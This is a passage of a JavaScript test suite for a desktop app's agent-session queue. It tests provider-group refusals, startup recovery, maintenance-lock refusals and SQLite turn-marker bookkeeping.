test('shared model task: a refused place stops the message instead of using another model', async () => {
  const row = {
    id: 'shared-refused', status: 'active', source: 'desktop', agentDeviceId: 'share:abc', remoteHostId: null,
    agentKind: 'claude-code', model: 'stored-model', workingDir: os.tmpdir(), providerId: 'shared-provider',
    permissionMode: 'ask', planModeEnabled: false,
  };
  const h = createHarness({
    supportsDeviceAgent: true,
    readSession: async () => row,
    renewSharedModelTask: async () => { throw new Error('[REMOTE_AGENT_SHARE_PAUSED] The owner paused this shared provider'); },
  });
  const realCreate = h.maker.createSession.bind(h.maker);
  h.maker.createSession = async (opts, ...rest) => Object.assign(await realCreate(opts, ...rest), { agentDeviceId: opts.agentDeviceId });
  try {
    await enqueue(h, row.id, { clientId: 'refused-1', text: 'first' });
    const session = h.maker.getSession(row.id);
    session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    await settleUntil(() => !h.queue.projection(row.id).active, 'the first turn ends');
    await h.queue.enqueue(row.id, { clientId: 'refused-2', text: 'second' }).catch(() => undefined);
    await settleUntil(() => h.queue.projection(row.id).error, 'the refusal is shown');
    assert.match(JSON.stringify(h.queue.projection(row.id).error), /REMOTE_AGENT_SHARE_PAUSED|paused/);
    assert.deepEqual(session.sent, ['first']);
  } finally {
    await h.queue.dispose();
  }
});

const groupMembershipCheck = bound => createHostProviderExecutionCheck({
  hostProviderBindings: { readProviderGroupBinding: id => bound.has(id) ? { providerId: 'anthropic', memberKey: 'member', at: 1 } : null },
  hostProviderGroups: { readProviderGroup: providerId => providerId === 'anthropic' ? { members: [] } : null },
});

for (const [source, agentDeviceId] of [['desktop', 'device-b'], ['desktop', 'share:abc'], ['scheduler', 'device-b']]) {
  test(`provider group: a ${source} task last run on ${agentDeviceId} is refused while it belongs to a group, and runs there when it does not`, { timeout: 30_000 }, async () => {
    const bound = new Set(['bound-cold', 'bound-archived']);
    const status = new Map([['bound-archived', 'archived']]);
    const created = [];
    const renewed = [];
    const h = createHarness({
      supportsDeviceAgent: true,
      readSession: async id => ({
        id, status: status.get(id) ?? 'active', source, agentDeviceId, remoteHostId: null, agentKind: 'claude-code',
        model: 'stored-model', workingDir: os.tmpdir(), providerId: 'anthropic', permissionMode: 'ask', planModeEnabled: false,
      }),
      admitLocalRoute: async () => assert.fail('another computer is not a local route'),
      renewSharedModelTask: async route => { renewed.push(route.sessionId); return false; },
      assertProviderExecutionSupported: groupMembershipCheck(bound),
    });
    const realCreate = h.maker.createSession.bind(h.maker);
    h.maker.createSession = async (opts, ...rest) => {
      created.push([opts.id, opts.agentDeviceId]);
      return Object.assign(await realCreate(opts, ...rest), { agentDeviceId: opts.agentDeviceId });
    };
    const refused = async (id, clientId) => {
      await h.queue.enqueue(id, { clientId, text: clientId });
      await settleUntil(() => h.queue.projection(id).error, `${id} shows the refusal`);
      assert.match(h.queue.projection(id).error, /does not yet support provider groups/);
    };
    try {
      await refused('bound-cold', 'cold');
      await assert.rejects(h.queue.enqueue('bound-archived', { clientId: 'archived', text: 'archived' }, undefined, {}), /does not yet support provider groups/);
      await assert.rejects(h.queue.restoreSession('bound-cold', async () => {}), /does not yet support provider groups/);
      assert.deepEqual([created, renewed], [[], []]);

      await enqueue(h, 'joins-later', { clientId: 'first', text: 'first' });
      const live = h.maker.getSession('joins-later');
      assert.deepEqual([created, live.sent], [[['joins-later', agentDeviceId]], ['first']]);
      live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
      await settleUntil(() => !h.queue.projection('joins-later').active, 'the first turn ends');
      bound.add('joins-later');
      await refused('joins-later', 'second');
      assert.deepEqual([created.length, renewed, live.sent], [1, [], ['first']]);
    } finally {
      await h.queue.dispose();
    }
  });
}

test('provider group: a task in a group cannot be moved to another computer or a shared model, and nothing is asked or changed', { timeout: 30_000 }, async t => {
  const bound = new Set(['grouped']);
  const asked = [];
  const r = await modelChangeRuntime(t, {
    queue: { supportsDeviceAgent: true, assertProviderExecutionSupported: groupMembershipCheck(bound) },
    readProviderGroupBinding: id => bound.has(id) ? { providerId: 'anthropic', memberKey: 'member', at: 1 } : null,
    agentLocation: {
      captureAccess: () => () => {},
      prepareAccess: async id => { asked.push(id); return () => {}; },
      async readRuntimeCatalog(id) {
        asked.push(id);
        return { stale: false, views: [{ id: 'remote-provider', connected: true, agents: ['claude-code'], source: 'user',
          remoteInvocationEnabled: true, routing: { 'claude-code': {} }, models: { 'claude-code': [switchModel('remote-model')] } }] };
      },
    },
  });
  const move = (id, agentDeviceId) => r.selection.switchAgent({
    sessionId: id, targetAgentKind: 'claude-code', model: 'remote-model', providerId: 'remote-provider', agentDeviceId });
  await r.createTask('grouped');
  const before = r.row('grouped');
  for (const agentDeviceId of ['device-b', 'share:abc']) {
    await assert.rejects(move('grouped', agentDeviceId), /does not yet support provider groups/);
  }
  assert.deepEqual([asked, r.row('grouped')], [[], before]);
  assert.equal(await r.selection.readIntent('grouped'), null);

  await r.createTask('ordinary');
  await move('ordinary', 'device-b');
  await r.runTurn('ordinary', 'moved');
  assert.deepEqual([r.row('ordinary').agent_device_id, asked.includes('device-b')], ['device-b', true]);
  bound.add('ordinary');
  asked.length = 0;
  await assert.rejects(r.selection.setModel('ordinary', 'remote-model', 'remote-provider'), /does not yet support provider groups/);
  assert.deepEqual(asked, []);
});

for (const member of [true, false]) {
  test(`provider group: the startup recovery retry ${member ? 'resends' : 'does not resend'} when the row ${member ? 'is' : 'is not'} a group device member`, async () => {
    const row = {
      id: 'group-device-restart', status: 'active', source: 'user', agentDeviceId: 'dev-group', remoteHostId: null,
      agentKind: 'claude-code', model: 'stored-model', workingDir: os.tmpdir(), providerId: 'p-dev',
      permissionMode: 'ask', planModeEnabled: false,
    };
    let retry = null;
    let creates = 0;
    const asked = [];
    const h = createHarness({
      supportsDeviceAgent: true,
      remoteStartupRecoveryDelayMs: () => 0,
      remoteStartupRecoverySetTimer: fn => { retry = fn; return setTimeout(() => {}, 0); },
      readSession: async () => row,
      admitsGroupDevice: () => true,
      groupDeviceMember: (id, read) => { asked.push([id, read.agentDeviceId, read.providerId]); return member; },
    });
    const realCreate = h.maker.createSession.bind(h.maker);
    h.maker.createSession = async opts => {
      creates += 1;
      if (creates === 1) throw new Error('[TIMEOUT] remote peer restarting');
      return realCreate(opts);
    };
    try {
      await h.queue.enqueue(row.id, { clientId: 'group-cold-1', text: 'hello group' });
      await settleUntil(() => retry !== null, 'the cold start schedules a recovery');
      assert.equal(h.queue.projection(row.id).autoResumePending?.reason, 'remote-startup-restart-recovery');
      retry();
      await settleUntil(() => !h.queue.projection(row.id).autoResumePending
        && (!member || (h.maker.getSession(row.id)?.sent.length ?? 0) > 0), 'the recovery settles');
      assert.equal(creates, member ? 2 : 1);
      assert.deepEqual(h.maker.getSession(row.id)?.sent ?? [], member ? ['hello group'] : []);
      assert.ok(asked.some(([id, device, provider]) => id === row.id && device === 'dev-group' && provider === 'p-dev'));
    } finally {
      await h.queue.dispose();
    }
  });
}

test('L342 controller bridge fixture', { timeout: 60_000, skip: process.env.CINDY_L342_TEST_BRIDGE !== '1' }, async t => {
  const agent = 'codex';
  const r = await modelChangeRuntime(t, { agent });
  const id = 'bridge-task';
  const models = ['big', 'big-alternate'].map(id => ({ ...switchModel(id), efforts: ['medium', 'high'],
    defaultEffort: id === 'big' ? 'high' : 'medium', supportsFastMode: true }));
  r.views.current = ['prov-a', 'prov-b'].map(id => ({ ...switchViews(agent)[0], id, models: { [agent]: models } }));
  await r.createTask(id);
  await r.selection.setEffort(id, 'high');
  const unknown = process.env.L342_FIXTURE_UNKNOWN === '1';
  await r.selection.setFastMode(id, unknown);
  await enqueue(r.h, id, { clientId: 'initial', text: 'work initial' });
  const live = r.h.maker.getSession(id);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.projection(id).active, 'the synthetic previous turn ends');
  const read = () => {
    const row = r.row(id);
    return { model: row.model, providerId: row.provider_id, effort: row.effort, fastMode: row.fast_mode === 1 };
  };
  const readEvents = () => r.h.events.filter(event => String(event.channel).startsWith('maker:session-credential-switch'));
  const rpc = createHostService({
    capabilities: async () => ({ supportsSessionAgentSwitch: true, supportsSessionAgentSwitchCas: true,
      hasFastMode: true, availableModels: models }),
    setSessionModel: (...args) => r.selection.setModel(...args),
    setSessionEffort: (...args) => r.selection.setEffort(...args),
    setSessionFastMode: (...args) => r.selection.setFastMode(...args),
  });
  const routes = {
    'maker:set-model': ['/api/sessions/set-model', ['sessionId','model','providerId','revision','selection']],
    'maker:set-effort': ['/api/sessions/set-effort', ['sessionId','effort']],
    'maker:set-fast-mode': ['/api/sessions/set-fast-mode', ['sessionId','fastMode']],
  };
  const snapshot = () => ({ row: read(), provider: getSessionProvider(id), intent: r.selection.projectIntent(id),
    pending: r.selection.hasPendingCredentialSwitch(id), events: readEvents(),
    sent: r.h.maker.getSession(id)?.sent ?? [], patches: r.h.events.filter(e => e.type === 'session_changed' && e.sessionId === id) });
  const write = body => process.stdout.write('L342_REPLY ' + JSON.stringify(body) + '\n');
  const lines = createInterface({ input: process.stdin });
  write({ seq: 0, result: snapshot() });
  for await (const line of lines) {
    const { seq, channel, args } = JSON.parse(line);
    try {
      if (channel === 'stop') { write({ seq, result:true }); break; }
      let result;
      if (channel === 'maker:get-capabilities') result = (await rpc('/api/capabilities', { agentKind: agent })).body;
      else if (channel === 'inspect') result = snapshot();
      else if (channel === 'settle') {
        if (args[0]) r.db.db.exec(`CREATE TEMP TRIGGER reject_deferred_route BEFORE UPDATE OF provider_id ON sessions
          WHEN NEW.provider_id = 'prov-b' BEGIN SELECT RAISE(ABORT, 'fixture write rolled back'); END`);
        live.running = false;
        await r.selection.onTurnSettled(id);
        await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('next'), 'the actual blocked send resumes');
        result = snapshot();
      } else if (channel === 'maker:get-session-agent-switch-intent') result = r.selection.projectIntent(id);
      else {
        const [route, keys] = routes[channel];
        const body = Object.fromEntries(keys.map((key, index) => [key, args[index]]));
        if (body.revision === null) delete body.revision;
        const answer = await runDeviceLinkInvokeContext({ controllerDeviceId: 'fixture-desktop',
          controllerPlatform: 'darwin', channel }, () => rpc(route, body));
        if (answer.status !== 200) throw new Error(JSON.stringify(answer));
        if (channel === 'maker:set-model') {
          assert.equal(answer.body.pendingUntilSend, true);
          live.requiresModelSwitchRebuild = async () => { live.running = true; return true; };
          await r.h.queue.enqueue(id, { clientId: 'bridge-send', text: 'next' });
          await settleUntil(() => r.selection.hasPendingCredentialSwitch(id) || r.h.queue.projection(id).error, 'accepted send hits real busy deferral');
          assert.equal(r.selection.hasPendingCredentialSwitch(id), true, JSON.stringify({ landings: r.landings,
            error: r.h.queue.projection(id).error, profile: live.options.providerId, model: live.model }));
        }
        result = answer.body;
      }
      write({ seq, result });
    } catch (error) { write({ seq, error: String(error?.stack ?? error) }); }
  }
  lines.close();
});

test('maintenance refuses IM and Hook direct markers under the send lock', async t => {
  let starts = 0;
  const maintenance = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const h = createHarness({ maintenance, markStarted: async () => { starts++; } });
  t.after(() => h.queue.dispose());
  const session = await h.maker.createSession({ id: 'im', agentKind: 'claude-code', workingDir: os.tmpdir() });
  h.queue.wireHostSession(session);
  const early = maintenance.captureAdmission();
  const fence = maintenance.prepare(new AbortController().signal);
  await fence.result;
  const [closed] = await Promise.allSettled([h.queue.beginImTurnUnderSendLock('im')]);
  assert.equal(starts, 0);
  assert.match(String(closed.reason), /MAINTENANCE_RETRY/);
  fence.cancel();
  await assert.rejects(h.queue.beginImTurnUnderSendLock('im', early), /MAINTENANCE_RETRY/);
  assert.equal(starts, 0);
});

test('releasing a queued IM reservation ends only a dispatched turn', async t => {
  const ended = [];
  const h = createHarness({ markEnded: id => ended.push(id) });
  t.after(() => h.queue.dispose());
  const session = await h.maker.createSession({ id: 'queued-im', agentKind: 'claude-code', workingDir: os.tmpdir() });
  h.queue.wireHostSession(session);
  for (const dispatched of [false, true]) {
    const abandon = await h.queue.beginImTurnUnderSendLock(session.id, () => {}, () => {});
    await abandon(dispatched);
    assert.deepEqual(ended, dispatched ? [session.id] : []);
  }
});

async function countStartupMarkerContinuations(id, row, workingDir, isTurnRunning) {
  let continuations = 0;
  const coordinator = { canResumeStartupInterruptedTurn: () => true, getGeneration: () => 1 };
  const startup = createStartupResumeDispatcher({
    coordinator: () => coordinator, ensureQueueRestored: async () => {}, isTurnRunning,
    readRow: async () => ({ ...row, id, status: 'active', workingDir }),
    networkWaits: () => ({ readAllStrict: () => [] }), usageLimitWaits: () => ({ readAllStrict: () => [] }),
    isSharedTaskActive: () => false, goalOwnsProbe: async () => false, scope: () => 'synthetic',
    isBoundaryPending: () => false, resumeScheduled: async () => null,
    async enqueue() { continuations++; return true; },
  });
  await startup.resume(id, 'synthetic-continuation', () => true, () => {});
  return continuations;
}

test('a replaced runtime ends its committed start marker without queuing a startup continuation', async t => {
  t = lifoCleanup(t);
  const database = await recoveryDatabase(t);
  const id = 'replaced-runtime-marker';
  await database.createTask(id);
  const maker = createFakeMaker();
  const sessionOptions = { id, agentKind: 'claude-code', workingDir: database.root };
  const original = await maker.createSession(sessionOptions);
  let endWrites = 0;
  let terminalEvents = 0;
  const executor = createTurnExecutor({
    getMaker: () => maker, assertCurrent() {}, isCurrent: () => true, isStoppingRuntime: () => false,
    hub: { publish() {} }, persistMessage: database.persistMessage,
    onPersistenceError: (_id, error) => { throw new Error(error); }, onTerminal() { terminalEvents++; },
    async markStarted(...args) {
      await markSessionTurnStartedDurable(...args);
      await maker.createSession(sessionOptions);
    },
    async markEnded(sessionId, at) {
      endWrites++;
      await markSessionTurnEndedDurable(sessionId, at);
    },
  });
  t.after(() => executor.close(id));
  await assert.rejects(executor.beginHostTurn(id, () => {}), /Host Session was replaced/);
  assert.notEqual(maker.getSession(id), original);
  assert.equal(executor.isRunning(id), false);
  const row = database.db.prepare('SELECT active_turn_started_at AS activeTurnStartedAt, last_turn_ended_at AS lastTurnEndedAt FROM sessions WHERE id = ?').get(id);
  assert.ok(row.activeTurnStartedAt > 0);
  const continuations = await countStartupMarkerContinuations(id, row, database.root, executor.isRunning);
  assert.deepEqual({ endWrites, continuations, terminalEvents }, { endWrites: 1, continuations: 0, terminalEvents: 0 });
  assert.ok(row.lastTurnEndedAt >= row.activeTurnStartedAt);
});

function readStartupTurnMarkers(database, id) {
  const reader = new Database(database.db.name, { readonly: true, fileMustExist: true });
  try {
    return reader.prepare('SELECT active_turn_started_at AS activeTurnStartedAt, last_turn_ended_at AS lastTurnEndedAt FROM sessions WHERE id = ?').get(id);
  } finally { reader.close(); }
}

for (const recovery of ['dispose', 'shutdown boundary', 'resume', 'owner change']) {
  test('a replaced runtime with a locked end marker handles ' + recovery, async t => {
    t = lifoCleanup(t);
    const database = await recoveryDatabase(t);
    const id = 'locked-replaced-runtime-marker';
    await database.createTask(id);
    database.db.pragma('busy_timeout = 0');
    const writer = new Database(database.db.name, { fileMustExist: true });
    const sessionOptions = { id, agentKind: 'claude-code', workingDir: database.root };
    const attempted = [];
    const writeFailures = [];
    const harness = createHarness({
      getOwner: getCurrentDbClientSnapshot,
      async markStarted(...args) {
        await markSessionTurnStartedDurable(...args);
        await harness.maker.createSession(sessionOptions);
        writer.exec('BEGIN IMMEDIATE');
      },
      async markEnded(sessionId, at, _assertAdmission, assertUndispatchedCurrent) {
        attempted.push(at);
        try { return await markSessionTurnEndedDurable(sessionId, at, assertUndispatchedCurrent); }
        catch (error) { writeFailures.push(error.code); throw error; }
      },
    });
    await harness.maker.createSession(sessionOptions);
    try {
      await assert.rejects(harness.queue.beginHostTurn(id), /Host Session was replaced/);
    } finally { writer.close(); }
    const before = readStartupTurnMarkers(database, id);
    assert.ok(before.activeTurnStartedAt > 0);
    assert.equal(before.lastTurnEndedAt, null);
    assert.equal(attempted.length, 1);
    assert.deepEqual(writeFailures, ['SQLITE_BUSY']);
    if (recovery === 'owner change') {
      const next = await recoveryDatabase(t);
      await next.createTask(id);
      await assert.rejects(harness.queue.dispose(), { name: 'AggregateError' });
      assert.deepEqual(readStartupTurnMarkers(next, id), { activeTurnStartedAt: null, lastTurnEndedAt: null });
      assert.deepEqual(readStartupTurnMarkers(database, id), before);
      assert.equal(attempted.length, 1);
      return;
    }
    if (recovery === 'shutdown boundary') {
      const boundary = createOwnerBoundaryStop({ beginStop: () => harness.queue.beginStop() });
      const result = await runOwnerBoundary(boundary, { dispose: () => harness.queue.dispose() });
      assert.deepEqual(result.errors, []);
    } else {
      if (recovery === 'resume') await harness.queue.resume(id, { resumeExecution: false });
      await harness.queue.dispose();
    }
    const after = readStartupTurnMarkers(database, id);
    const continuations = await countStartupMarkerContinuations(id, after, database.root, () => false);
    const terminalEvents = harness.events.filter(event => event.event?.type === 'done').length;
    assert.deepEqual({ endedAt: after.lastTurnEndedAt, continuations, terminalEvents, attempted }, {
      endedAt: attempted[0], continuations: 0, terminalEvents: 0, attempted: [attempted[0], attempted[0]],
    });
  });
}

for (const outcome of ['release', 'dispose', 'release interrupted by another hold', 'owner change after interrupted release']) {
  test('profile hold defers a replaced runtime end marker before ' + outcome, async t => {
    t = lifoCleanup(t);
    const database = await recoveryDatabase(t);
    const id = 'held-replaced-runtime-marker';
    await database.createTask(id);
    const startedAt = Date.now();
    const endedAt = startedAt + 1;
    let now = startedAt;
    t.mock.method(Date, 'now', () => now);
    const owner = getCurrentDbClientSnapshot();
    const sessionOptions = { id, agentKind: 'claude-code', workingDir: database.root };
    const endWrites = [];
    const harness = createHarness({
      getOwner: getCurrentDbClientSnapshot,
      async markStarted(...args) {
        await markSessionTurnStartedDurable(...args);
        now = endedAt;
        harness.queue.holdForDesktop(HELD);
        await harness.maker.createSession(sessionOptions);
      },
      async markEnded(sessionId, at, _assertAdmission, assertUndispatchedCurrent) {
        const written = await markSessionTurnEndedDurable(sessionId, at, assertUndispatchedCurrent);
        if (written) endWrites.push(at);
        return written;
      },
    });
    t.after(() => harness.queue.dispose());
    await harness.maker.createSession(sessionOptions);
    await assert.rejects(harness.queue.beginHostTurn(id), /Host Session was replaced/);
    assert.equal(getCurrentDbClientSnapshot(), owner);
    assert.equal(harness.queue.isHeldForDesktop(), true);
    assert.deepEqual({ row: readStartupTurnMarkers(database, id), endWrites }, {
      row: { activeTurnStartedAt: startedAt, lastTurnEndedAt: null }, endWrites: [],
    });
    await assert.rejects(harness.queue.resume(id), isHeldRefusal);
    now = endedAt + 10_000;
    if (outcome === 'dispose') {
      await harness.queue.dispose();
      assert.deepEqual(readStartupTurnMarkers(database, id), { activeTurnStartedAt: startedAt, lastTurnEndedAt: null });
      assert.deepEqual(endWrites, []);
      return;
    }
    if (outcome === 'release interrupted by another hold' || outcome === 'owner change after interrupted release') {
      const first = harness.queue.releaseDesktopHold();
      harness.queue.holdForDesktop(HELD);
      assert.equal(await first, false);
      assert.equal(harness.queue.isHeldForDesktop(), true);
      assert.equal(harness.maker.getSession(id), null);
      assert.deepEqual(readStartupTurnMarkers(database, id), { activeTurnStartedAt: startedAt, lastTurnEndedAt: null });
      assert.deepEqual(endWrites, []);
    }
    if (outcome === 'owner change after interrupted release') {
      const next = await recoveryDatabase(t);
      await next.createTask(id);
      await assert.rejects(harness.queue.dispose(), { name: 'AggregateError' });
      assert.deepEqual(readStartupTurnMarkers(next, id), { activeTurnStartedAt: null, lastTurnEndedAt: null });
      assert.deepEqual(readStartupTurnMarkers(database, id), { activeTurnStartedAt: startedAt, lastTurnEndedAt: null });
      assert.deepEqual(endWrites, []);
      return;
    }
    assert.equal(await harness.queue.releaseDesktopHold(), true);
    assert.equal(harness.queue.isHeldForDesktop(), false);
    const row = readStartupTurnMarkers(database, id);
    assert.deepEqual({ row, endWrites, continuations: await countStartupMarkerContinuations(id, row, database.root, () => false) }, {
      row: { activeTurnStartedAt: startedAt, lastTurnEndedAt: endedAt }, endWrites: [endedAt], continuations: 0,
    });
  });
}

for (const writerLocked of [true, false]) {
  const reason = writerLocked ? 'a SQLite writer lock refuses the start marker' : 'the reservation is cancelled';
  test('resuming the input queue does not end an undispatched IM turn after ' + reason, async t => {
    t = lifoCleanup(t);
    const database = await recoveryDatabase(t);
    const id = 'im-recovery-marker';
    await database.createTask(id);
    const startedAt = getSessionInterruptionBootAt() - 10_000;
    if (writerLocked) database.db.prepare('UPDATE sessions SET active_turn_started_at = ? WHERE id = ?').run(startedAt, id);
    database.db.exec('CREATE TABLE end_marker_writes (session_id TEXT);'
      + 'CREATE TRIGGER observe_end_marker AFTER UPDATE OF last_turn_ended_at ON sessions '
      + 'BEGIN INSERT INTO end_marker_writes VALUES (NEW.id); END;');
    const h = createHarness({
      markStarted: markSessionTurnStartedDurable,
      async markEnded(sessionId, at) { markSessionTurnEnded(sessionId, at); await drainSessionActiveTurnWrites(sessionId); },
    });
    t.after(() => h.queue.dispose());
    await h.maker.createSession({ id, agentKind: 'claude-code', workingDir: database.root });
    const pending = () => listInterruptedPendingRows({ sessionId: id });
    const expectedPending = writerLocked ? [{ sessionId: id, startedAt }] : [];
    assert.deepEqual(await pending(), expectedPending);
    const reserve = () => h.queue.beginImTurnUnderSendLock(id, () => {}, () => {}, writerLocked);
    if (writerLocked) {
      const writer = new Database(database.db.name, { fileMustExist: true });
      try {
        writer.exec('BEGIN IMMEDIATE');
        await assert.rejects(reserve(), { code: 'SQLITE_BUSY' });
      } finally { writer.close(); }
    } else {
      await (await reserve())();
    }
    await h.queue.resume(id, { resumeExecution: false });
    const { endedAt } = database.db.prepare('SELECT last_turn_ended_at AS endedAt FROM sessions WHERE id = ?').get(id);
    const { writes } = database.db.prepare('SELECT COUNT(*) AS writes FROM end_marker_writes WHERE session_id = ?').get(id);
    assert.deepEqual({ endedAt, writes, pending: await pending() }, { endedAt: null, writes: 0, pending: expectedPending });
  });
}

test('maintenance refuses an MCP card after the first boundary read spans a fence', async t => {
  const maintenance = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const reading = Promise.withResolvers();
  const resume = Promise.withResolvers();
  const h = createHarness({ maintenance, getOwner: () => 'owner', loadClearBoundary: async () => {
    reading.resolve(); await resume.promise; return null;
  } });
  t.after(() => h.queue.dispose());
  const send = h.queue.sendAppMessage('card', { serverId: 'test', tool: { name: 'test' } },
    [{ type: 'text', text: 'late card' }], async () => {});
  await reading.promise;
  maintenance.prepare(new AbortController().signal).cancel();
  resume.resolve();
  const [result] = await Promise.allSettled([send]);
  assert.match(String(result.reason), /MAINTENANCE_RETRY/);
  assert.deepEqual(h.maker.getSession('card')?.sent ?? [], []);
  assert.equal(h.queue.hasQueuedItems('card'), false);
});

test('maintenance rejects Device Link direct sends before opening a turn, including across its lock', { timeout: 10000 }, async t => {
  const gate = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const h = createHarness({ maintenance: gate });
  t.after(() => h.queue.dispose());
  const id = 'direct-maintenance';
  let boundary = Promise.resolve();
  let invoke;
  registerMakerSessionSendHandler({ handle(_, handler) { invoke = () => handler(null, id, 'new', {}); } },
    { captureNewInput: gate.captureAdmission, sendToAgentAccepted: h.queue.send,
      assertRemoteInputControlBoundary: async (...args) => { await boundary; return h.queue.assertRemoteInputControlBoundary(...args); } });
  const blocked = gate.prepare(new AbortController().signal);
  await blocked.result;
  const [refused] = await Promise.allSettled([invoke()]);
  assert.deepEqual(h.maker.sessions.get(id)?.sent ?? [], []);
  assert.match(String(refused.reason), /MAINTENANCE_RETRY/);
  blocked.cancel();
  const authorized = Promise.withResolvers();
  boundary = authorized.promise;
  const delayedAuthorization = invoke();
  gate.prepare(new AbortController().signal).cancel();
  authorized.resolve();
  await assert.rejects(delayedAuthorization, /MAINTENANCE_RETRY/);
  const lock = await holdSendLock(id);
  const delayed = h.queue.send(id, 'late', {});
  gate.prepare(new AbortController().signal).cancel();
  await lock.release();
  await assert.rejects(delayed, /MAINTENANCE_RETRY/);
  assert.deepEqual(h.maker.sessions.get(id)?.sent ?? [], []);
});

test('maintenance rejects priority reservation before changing queue or interrupting a worker', async t => {
  const gate = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const h = createHarness({ maintenance: gate });
  t.after(() => h.queue.dispose());
  const queue = h.queue.orcaCoordinator();
  const id = 'worker';
  await queue.ensureQueueRestored(id);
  const beforeNewInput = gate.captureAdmission(true);
  const attempt = gate.prepare(new AbortController().signal);
  await attempt.result;
  let interrupted = 0;
  const reserve = opts => queue.reserveNextInput(id, { clientId: 'interrupt', text: 'new', createdAt: 1,
    chatMessage: { role: 'user', content: 'new' }, createOpts: {}, persistedContent: 'new' },
    { onReserved() { interrupted++; }, ...opts });
  const outcome = await Promise.allSettled([Promise.resolve().then(() => reserve({}))]);
  assert.equal(interrupted, 0);
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);
  assert.match(String(outcome[0].reason), /MAINTENANCE_RETRY/);
  attempt.cancel();
  assert.throws(() => reserve({ beforeNewInput }), /MAINTENANCE_RETRY/);
  assert.equal(interrupted, 0);
});

test('maintenance refusal leaves the archived task, notifications and dispatch untouched', async t => {
  const gate = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const restoring = Promise.withResolvers();
  const resume = Promise.withResolvers();
  let status = 'archived';
  let published = 0;
  const h = createHarness({ maintenance: gate, readSession: async id => ({ id, status, agentKind: 'claude-code',
    model: 'm', workingDir: os.tmpdir(), providerId: 'xd' }),
    async restoreArchivedSessionForSend(_id, options) {
      restoring.resolve();
      await resume.promise;
      options.assertAdmitted();
      options.beforeRestoreWrite?.();
      status = 'active';
      published++;
    },
  });
  t.after(() => h.queue.dispose());
  const request = h.queue.enqueue('archived', { clientId: 'click', text: 'new' }, undefined, {});
  await restoring.promise;
  const attempt = gate.prepare(new AbortController().signal);
  resume.resolve();
  await assert.rejects(request, /MAINTENANCE_RETRY/);
  assert.deepEqual([status, published, h.maker.sessions.get('archived')?.sent ?? []], ['archived', 0, []]);
  attempt.cancel();
});

function trackDatabaseTx(t, after = () => {}) {
  const original = unitDatabase.tx;
  const labels = [];
  unitDatabase.tx = async (label, ...args) => {
    const result = await original(label, ...args);
    labels.push(label);
    await after(label);
    return result;
  };
  t.after(() => { unitDatabase.tx = original; });
  return labels;
}

async function archivedRestoreTask(t, id) {
  await unitDatabase.exec("INSERT OR REPLACE INTO sessions(id,title,source,status,agent_kind,working_dir,created_at,updated_at) VALUES (?,?,?,?,?,?,?,?)",
    [id, 'Archived restore fixture', 'desktop', 'archived', 'claude-code', os.tmpdir(), 1, 1]);
  t.after(() => unitDatabase.exec('DELETE FROM sessions WHERE id = ?', [id]));
}

function archivedRestoreReadSession() {
  return async sessionId => {
    const row = await unitDatabase.queryOne('SELECT status FROM sessions WHERE id = ?', [sessionId]);
    return { id: sessionId, status: row?.status ?? 'archived', source: 'desktop', agentKind: 'claude-code',
      model: 'stored-model', workingDir: os.tmpdir(), providerId: 'xd', permissionMode: 'ask', planModeEnabled: false };
  };
}

test('maintenance during noteSessionsRestoring keeps the archived task and dispatches nothing', { timeout: 10_000 }, async t => {
  ensureUnitOwner();
  const id = 'maintenance-restore-note';
  const gate = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const entered = Promise.withResolvers();
  const release = Promise.withResolvers();
  setSessionRestoreObserver(async () => { entered.resolve(); await release.promise; });
  t.after(() => setSessionRestoreObserver(null));
  await archivedRestoreTask(t, id);
  const published = [];
  const taskRestore = createHostTaskRestore({ getOwner: () => getCurrentDbClientSnapshot()?.client,
    publish: event => published.push(event) });
  const labels = trackDatabaseTx(t);
  const h = createHarness({ maintenance: gate, readSession: archivedRestoreReadSession(),
    restoreArchivedSessionForSend: taskRestore.restoreArchivedSessionForSend });
  t.after(() => h.queue.dispose());
  const scope = new AbortController();
  const request = h.queue.enqueue(id, { clientId: 'restore-note', text: 'continue' }, undefined, {});
  request.catch(() => {});
  await entered.promise;
  const attempt = gate.prepare(scope.signal);
  release.resolve();
  await assert.rejects(request, /MAINTENANCE_RETRY/);
  const row = await unitDatabase.queryOne('SELECT status FROM sessions WHERE id = ?', [id]);
  assert.equal(labels.filter(label => label === 'sessions.setStatus').length, 0);
  assert.deepEqual([row.status, published.length, h.queue.hasQueuedItems(id), h.maker.getSession(id)?.sent.length ?? 0],
    ['archived', 0, false, 0]);
  attempt.cancel();
});

test('maintenance after the session status write rejects before enqueue', { timeout: 10_000 }, async t => {
  ensureUnitOwner();
  const id = 'maintenance-restore-after-write';
  const gate = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  await archivedRestoreTask(t, id);
  const taskRestore = createHostTaskRestore({ getOwner: () => getCurrentDbClientSnapshot()?.client, publish: () => {} });
  let attempt;
  const labels = trackDatabaseTx(t, label => {
    if (label === 'sessions.setStatus') attempt = gate.prepare(new AbortController().signal);
  });
  const h = createHarness({ maintenance: gate, readSession: archivedRestoreReadSession(),
    restoreArchivedSessionForSend: taskRestore.restoreArchivedSessionForSend });
  t.after(() => h.queue.dispose());
  await assert.rejects(h.queue.enqueue(id, { clientId: 'restore-after-write', text: 'continue' }, undefined, {}),
    /MAINTENANCE_RETRY/);
  const row = await unitDatabase.queryOne('SELECT status FROM sessions WHERE id = ?', [id]);
  assert.deepEqual([labels.filter(label => label === 'sessions.setStatus').length, row.status,
    h.queue.hasQueuedItems(id), h.maker.getSession(id)?.sent.length ?? 0], [1, 'active', false, 0]);
  attempt.cancel();
});

test('an archived task restores, enqueues and dispatches without maintenance', { timeout: 10_000 }, async t => {
  ensureUnitOwner();
  const id = 'maintenance-restore-open';
  await archivedRestoreTask(t, id);
  const published = [];
  const taskRestore = createHostTaskRestore({ getOwner: () => getCurrentDbClientSnapshot()?.client,
    publish: event => published.push(event) });
